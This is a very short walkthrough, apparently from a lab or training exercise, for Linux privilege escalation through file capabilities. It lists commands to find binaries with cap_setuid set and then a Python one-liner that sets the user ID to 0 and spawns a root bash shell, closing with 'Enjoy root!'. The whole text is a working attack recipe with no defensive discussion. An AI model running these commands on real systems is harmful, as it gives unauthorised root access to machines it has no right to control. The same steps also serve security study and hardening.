1. In command prompt type: getcap -r / 2>/dev/null
2. From the output, notice the value of the “cap_setuid” capability.
+ep means permit everything

 In command prompt type: /usr/bin/python2.6 -c 'import os; os.setuid(0); os.system("/bin/bash")'
Enjoy root!
